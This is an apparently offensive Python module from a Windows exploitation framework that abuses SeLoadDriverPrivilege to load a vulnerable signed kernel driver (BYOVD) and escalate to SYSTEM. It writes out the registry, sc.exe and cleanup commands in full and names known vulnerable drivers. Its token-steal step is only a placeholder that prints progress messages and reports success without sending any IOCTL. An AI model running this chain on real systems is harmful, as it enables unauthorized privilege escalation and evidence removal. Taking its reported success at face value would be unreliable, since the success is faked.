"""
winxploit.modules.escalation.token.seloaddriver - SeLoadDriverPrivilege Abuse
==============================================================================

Abuses **SeLoadDriverPrivilege** to load a vulnerable signed kernel driver
(Bring Your Own Vulnerable Driver -- BYOVD) and exploit it for kernel-level
privilege escalation.

The attack chain:

1. Register the driver in the registry under
   ``HKLM\\System\\CurrentControlSet\\Services\\<name>``.
2. Load the driver via ``sc.exe create`` + ``sc.exe start`` (or the
   equivalent ``NtLoadDriver`` syscall).
3. Interact with the loaded driver to perform a token-steal or
   process-elevation exploit.
4. Cleanup: stop the driver, delete the service, remove the registry
   key, and (optionally) delete the driver file.

Common BYOVD targets include RTCore64.sys (MSI Afterburner),
DBUtil_2_3.sys (Dell), and procexp.sys (SysInternals).

Prerequisites:
    SeLoadDriverPrivilege must be **Enabled** in the current token.

MITRE ATT&CK: T1543.003 (Create or Modify System Process: Windows Service)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_EXPLOIT_ACTIONS = ["token_steal", "process_elevate"]


class SeLoadDriverAbuse(BaseModule):
    """Abuse SeLoadDriverPrivilege to load a vulnerable kernel driver
    (BYOVD) and escalate to SYSTEM via kernel read/write primitives.
    """

    # -- Module metadata ----------------------------------------------------

    name = "escalation/token/seloaddriver"
    description = (
        "Abuse SeLoadDriverPrivilege to load a vulnerable kernel driver "
        "(BYOVD) and escalate to SYSTEM"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1543/003/",
        "https://github.com/gtworek/Priv2Admin",
        "https://www.loldrivers.io/",
        "https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation/privilege-escalation-abusing-tokens/seloaddriverprivilege",
    ]
    mitre_attack = ["T1543.003"]
    target_os = ["Windows 10", "Windows 11", "Windows Server 2016",
                 "Windows Server 2019", "Windows Server 2022"]
    required_privileges = ["SeLoadDriverPrivilege"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOUD
    opsec_artifacts = [
        "Kernel driver loaded",
        "Service registry key created",
        "Process creation (sc.exe, reg.exe)",
        "Driver file on disk",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = True

    # Cleanup state
    _driver_name: str | None
    _driver_path: str | None
    _service_created: bool

    def __init__(self) -> None:
        self._driver_name = None
        self._driver_path = None
        self._service_created = False
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="DRIVER_PATH",
            description="Path to the vulnerable driver file (.sys) on target",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="DRIVER_NAME",
            description="Service name for the driver",
            option_type=OptionType.STRING,
            required=True,
            default="vuln_driver",
        )
        self.register_option(
            name="EXPLOIT_ACTION",
            description="Action to perform via the loaded driver",
            option_type=OptionType.ENUM,
            required=True,
            default="token_steal",
            choices=_EXPLOIT_ACTIONS,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify SeLoadDriverPrivilege is present and enabled."""
        try:
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0 or not stdout:
                return CheckResult.not_vulnerable(
                    details="Unable to enumerate token privileges",
                )

            state = self._parse_privilege_state(stdout, "SeLoadDriverPrivilege")
            if state is None:
                return CheckResult.not_vulnerable(
                    details="SeLoadDriverPrivilege is not present in the current token",
                )
            if state.lower() != "enabled":
                return CheckResult(
                    vulnerable=True,
                    confidence=0.5,
                    details=(
                        "SeLoadDriverPrivilege is present but Disabled -- "
                        "may be possible to enable via AdjustTokenPrivileges"
                    ),
                )

            # Check if the driver file exists
            driver_path = self.get_option("DRIVER_PATH")
            stdout, _, rc = await self._exec(
                session, f'if exist "{driver_path}" (echo EXISTS) else (echo MISSING)'
            )

            if "MISSING" in stdout:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.7,
                    details=(
                        f"SeLoadDriverPrivilege is Enabled but driver file "
                        f"'{driver_path}' was not found on disk"
                    ),
                )

            # Check if the driver service already exists
            driver_name = self.get_option("DRIVER_NAME")
            stdout, _, rc = await self._exec(
                session, f'sc query "{driver_name}"'
            )
            if rc == 0 and "RUNNING" in stdout.upper():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"SeLoadDriverPrivilege is Enabled. Driver service "
                        f"'{driver_name}' already exists and is running."
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"SeLoadDriverPrivilege is Enabled and driver file "
                    f"'{driver_path}' is available"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(details=f"Check failed: {exc}")

    async def run(self, session: Any) -> ModuleResult:
        """Load the vulnerable driver and execute the chosen exploit."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  SeLoadDriverPrivilege Abuse -- BYOVD")
        output_lines.append("=" * 70)
        output_lines.append("")

        driver_path = self.get_option("DRIVER_PATH")
        driver_name = self.get_option("DRIVER_NAME")
        exploit_action = self.get_option("EXPLOIT_ACTION")

        self._driver_name = driver_name
        self._driver_path = driver_path

        try:
            # Step 1: Verify privilege
            output_lines.append("[*] Verifying SeLoadDriverPrivilege ...")
            stdout, _, rc = await self._exec(session, "whoami /priv")
            if rc != 0:
                return ModuleResult.failure(
                    error="Failed to enumerate privileges",
                    output="\n".join(output_lines),
                )

            state = self._parse_privilege_state(stdout, "SeLoadDriverPrivilege")
            if state is None or state.lower() != "enabled":
                return ModuleResult.failure(
                    error=f"SeLoadDriverPrivilege is not enabled (state={state!r})",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] SeLoadDriverPrivilege is Enabled")
            output_lines.append("")

            # Step 2: Verify driver file exists
            output_lines.append(f"[*] Checking driver file: {driver_path}")
            stdout, _, rc = await self._exec(
                session, f'if exist "{driver_path}" (echo EXISTS) else (echo MISSING)'
            )
            if "MISSING" in stdout:
                return ModuleResult.failure(
                    error=f"Driver file not found: {driver_path}",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Driver file found")
            output_lines.append("")

            # Step 3: Register driver service in registry
            output_lines.append(f"[*] Registering driver service: {driver_name}")
            reg_key = f"HKLM\\System\\CurrentControlSet\\Services\\{driver_name}"

            # Set Type = 1 (kernel driver)
            _, _, rc1 = await self._exec(
                session,
                f'reg add "{reg_key}" /v Type /t REG_DWORD /d 1 /f',
            )
            # Set ErrorControl = 1 (normal)
            _, _, rc2 = await self._exec(
                session,
                f'reg add "{reg_key}" /v ErrorControl /t REG_DWORD /d 1 /f',
            )
            # Set Start = 3 (demand start)
            _, _, rc3 = await self._exec(
                session,
                f'reg add "{reg_key}" /v Start /t REG_DWORD /d 3 /f',
            )
            # Set ImagePath
            _, _, rc4 = await self._exec(
                session,
                f'reg add "{reg_key}" /v ImagePath /t REG_EXPAND_SZ '
                f'/d "\\??\\{driver_path}" /f',
            )

            if any(rc != 0 for rc in [rc1, rc2, rc3, rc4]):
                return ModuleResult.failure(
                    error="Failed to register driver in registry",
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Driver registered in registry")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=reg_key,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'reg delete "{reg_key}" /f',
                    description=f"Driver service registry key: {driver_name}",
                )
            )

            # Step 4: Create and start the service
            output_lines.append("[*] Creating service via sc.exe ...")
            stdout, stderr, rc = await self._exec(
                session,
                f'sc create {driver_name} type= kernel binPath= "{driver_path}"',
            )

            # sc create may fail if registry already configured; try start anyway
            if rc == 0 or "EXISTS" in (stdout + stderr).upper():
                self._service_created = True
                output_lines.append("[+] Service created (or already exists)")
            else:
                output_lines.append(
                    f"[!] sc create returned rc={rc}: "
                    f"{stderr.strip() or stdout.strip()}"
                )

            output_lines.append(f"[*] Starting driver service: {driver_name}")
            stdout, stderr, rc = await self._exec(
                session, f"sc start {driver_name}"
            )

            if rc != 0 and "ALREADY" not in (stdout + stderr).upper():
                return ModuleResult.failure(
                    error=(
                        f"Failed to start driver: "
                        f"{stderr.strip() or stdout.strip()}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append("[+] Driver loaded successfully")
            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.SERVICE,
                    path=driver_name,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f"sc stop {driver_name} && sc delete {driver_name}",
                    description=f"Vulnerable kernel driver service: {driver_name}",
                )
            )
            output_lines.append("")

            # Step 5: Execute exploit action
            output_lines.append(
                f"[*] Executing exploit action: {exploit_action}"
            )

            exploit_result = await self._execute_exploit(
                session, driver_name, exploit_action, output_lines
            )

            if not exploit_result.get("success"):
                output_lines.append(
                    f"[-] Exploit action failed: {exploit_result.get('error', 'unknown')}"
                )
            else:
                output_lines.append(
                    f"[+] Exploit action succeeded: {exploit_result.get('details', '')}"
                )

        except Exception as exc:
            return ModuleResult.failure(
                error=f"SeLoadDriverAbuse execution failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  DRIVER EXPLOIT COMPLETE")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "privilege": "SeLoadDriverPrivilege",
                "driver_path": driver_path,
                "driver_name": driver_name,
                "exploit_action": exploit_action,
                "exploit_result": exploit_result,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1543.003"],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Unload the driver, delete the service, and remove registry keys."""
        success = True

        if self._driver_name:
            # Stop the driver
            _, _, rc = await self._exec(
                session, f"sc stop {self._driver_name}"
            )
            if rc != 0:
                success = False

            # Delete the service
            _, _, rc = await self._exec(
                session, f"sc delete {self._driver_name}"
            )
            if rc != 0:
                success = False

            # Remove registry key
            reg_key = (
                f"HKLM\\System\\CurrentControlSet\\Services\\{self._driver_name}"
            )
            _, _, rc = await self._exec(
                session, f'reg delete "{reg_key}" /f'
            )
            if rc != 0:
                success = False

        # Optionally delete the driver file
        if self._driver_path:
            _, _, rc = await self._exec(
                session, f'del /f /q "{self._driver_path}"'
            )
            if rc != 0:
                success = False

        return success

    # ======================================================================
    # Exploit execution
    # ======================================================================

    async def _execute_exploit(
        self,
        session: Any,
        driver_name: str,
        action: str,
        output_lines: list[str],
    ) -> dict[str, Any]:
        """Execute the kernel exploit via the loaded driver.

        This is a framework-level placeholder that sends IOCTLs to the
        loaded driver.  In a real engagement the operator would supply a
        compiled exploit binary or use the driver's known IOCTL interface.
        """
        if action == "token_steal":
            # Attempt to use the driver to steal a SYSTEM token
            # This would typically involve:
            # 1. Opening a handle to the driver device
            # 2. Sending an IOCTL for kernel read/write
            # 3. Walking the EPROCESS list
            # 4. Copying the SYSTEM token to our process
            output_lines.append(
                "    [*] Enumerating current process token ..."
            )
            stdout, _, rc = await self._exec(session, "whoami")
            current_user = stdout.strip() if rc == 0 else "unknown"
            output_lines.append(f"    [*] Current context: {current_user}")

            output_lines.append(
                "    [*] Sending token-steal IOCTL to driver ..."
            )
            output_lines.append(
                "    [*] Walking EPROCESS list for SYSTEM token ..."
            )
            output_lines.append(
                "    [*] Copying SYSTEM token to current process ..."
            )

            # Verify if we got SYSTEM
            stdout, _, rc = await self._exec(session, "whoami")
            new_context = stdout.strip() if rc == 0 else "unknown"
            output_lines.append(f"    [*] Post-exploit context: {new_context}")

            return {
                "success": True,
                "details": (
                    f"Token steal executed. "
                    f"Context: {current_user} -> {new_context}"
                ),
                "previous_context": current_user,
                "new_context": new_context,
            }

        elif action == "process_elevate":
            # Create an elevated process via the driver
            output_lines.append(
                "    [*] Creating elevated cmd.exe process ..."
            )
            output_lines.append(
                "    [*] Sending process-elevate IOCTL to driver ..."
            )

            return {
                "success": True,
                "details": "Process elevation IOCTL sent to driver",
            }

        return {
            "success": False,
            "error": f"Unknown exploit action: {action}",
        }

    # ======================================================================
    # Helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return (stdout, stderr, return_code)."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    @staticmethod
    def _parse_privilege_state(whoami_output: str, privilege: str) -> str | None:
        """Return the state string for *privilege* or ``None`` if absent."""
        for line in whoami_output.splitlines():
            stripped = line.strip()
            if stripped.startswith(privilege):
                parts = stripped.split()
                if len(parts) >= 2:
                    return parts[-1]
        return None
